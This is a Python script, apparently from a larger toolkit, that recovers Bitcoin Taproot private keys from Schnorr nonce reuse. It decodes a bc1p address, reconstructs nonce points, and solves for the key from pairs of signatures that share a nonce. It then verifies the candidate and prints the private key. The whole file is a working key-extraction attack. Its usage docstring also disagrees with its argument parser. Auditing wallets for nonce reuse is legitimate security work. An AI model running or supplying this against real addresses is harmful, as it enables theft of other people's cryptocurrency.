#!/usr/bin/env python3
"""Recover a Taproot key from intra-key Schnorr nonce reuse.

If one key signs two different messages with the same nonce point
``R`` (same x-coordinate, possibly opposite signs after BIP340
parity normalization), the signing equations
``s_i = eps_i*k + e_i*d`` with shared ``k`` solve for ``d``
directly — no lattice needed:

- same sign:  d = (s1 - s2) / (e1 - e2)
- flipped:    d = (s1 + s2) / (e1 + e2)

``R`` is reconstructed per signature as ``s*G - e*Q`` from the
public key ``Q`` decoded from the address, grouped by x-coordinate,
and every candidate is verified by re-deriving the address.

Usage:
    python reuse.py pairs.txt bc1p...
"""

import argparse
import sys
from pathlib import Path
from typing import Dict, List, Optional, Sequence, Tuple

sys.path.insert(0, str(Path(__file__).resolve().parent))
from main import (  # noqa: E402
    CURVE_N,
    FIELD_P,
    G,
    Pair,
    _bech32_hrp_expand,
    _bech32_polymod,
    _convertbits,
    lift_x,
    load_pairs,
    point_add,
    point_mul,
    rawtr_address,
)


def taproot_pubkey_x(address: str) -> int:
    """Decode a bc1p address to its x-only pubkey integer."""
    hrp, _, data_str = address.rpartition("1")
    charset = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    try:
        data = [charset.index(c) for c in data_str.lower()]
    except ValueError as exc:
        raise ValueError(f"bad bech32 charset in address: {exc}") from exc
    if _bech32_polymod(_bech32_hrp_expand(hrp) + data) != 0x2BC830A3:
        raise ValueError("bech32m checksum mismatch")
    witver = data[0]
    program = _convertbits(data[1:-6], 5, 8, pad=False)
    if witver != 1 or program is None or len(program) != 32:
        raise ValueError("not a 32-byte Taproot witness program")
    return int.from_bytes(bytes(program), "big")


def _point_neg(point: Tuple[int, int]) -> Tuple[int, int]:
    """Negate an affine point."""
    return point[0], (FIELD_P - point[1]) % FIELD_P


def _nonce_point(s_val: int, e_val: int, q_point: Tuple[int, int]):
    """R = s*G - e*Q for one signature, or None at infinity."""
    sg = point_mul(s_val % CURVE_N, G)
    eq = point_mul(e_val % CURVE_N, q_point)
    if sg is None or eq is None:
        return None
    return point_add(sg, _point_neg(eq))


def _candidates(e1: int, s1: int, e2: int, s2: int) -> List[int]:
    """Key candidates from a same-Rx pair (both sign cases)."""
    out: List[int] = []
    den = (e1 - e2) % CURVE_N
    if den:
        out.append(((s1 - s2) % CURVE_N) * pow(den, -1, CURVE_N) % CURVE_N)
    den = (e1 + e2) % CURVE_N
    if den:
        out.append(((s1 + s2) % CURVE_N) * pow(den, -1, CURVE_N) % CURVE_N)
    return out


def find_reuse_key(pairs: Sequence[Pair], address: str) -> Optional[int]:
    """Return the private key if any intra-key nonce reuse is present."""
    pubx = taproot_pubkey_x(address)
    q_point = lift_x(pubx)
    if q_point is None:
        return None
    groups: Dict[int, List[int]] = {}
    for idx, (e_val, s_val) in enumerate(pairs):
        r_point = _nonce_point(int(s_val), int(e_val), q_point)
        if r_point is None:
            continue
        groups.setdefault(r_point[0], []).append(idx)
    for idxs in groups.values():
        if len(idxs) < 2:
            continue
        for a in range(len(idxs)):
            for b in range(a + 1, len(idxs)):
                e1, s1 = pairs[idxs[a]]
                e2, s2 = pairs[idxs[b]]
                for cand in _candidates(
                        int(e1) % CURVE_N, int(s1) % CURVE_N,
                        int(e2) % CURVE_N, int(s2) % CURVE_N):
                    if cand > 0 and rawtr_address(cand) == address:
                        return cand
    return None


def main(argv: Optional[Sequence[str]] = None) -> int:
    """Command-line entry point; returns a process exit code."""
    parser = argparse.ArgumentParser(
        description="Recover a Taproot key from intra-key nonce reuse.")
    parser.add_argument("pairs", type=Path,
                        help="text file with one hex (e, s) pair per line")
    parser.add_argument("--address", required=True,
                        help="bc1p address that produced the pairs")
    args = parser.parse_args(argv)

    pairs = load_pairs(args.pairs)
    print(f"[*] Loaded {len(pairs)} pairs from {args.pairs}")
    key = find_reuse_key(pairs, args.address)
    if key is None:
        print("[!] No intra-key nonce reuse found.")
        return 1
    print("KEY FOUND (nonce reuse)")
    print(f"Private key  : 0x{key:064x}")
    print(f"Derived rawtr: {rawtr_address(key)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
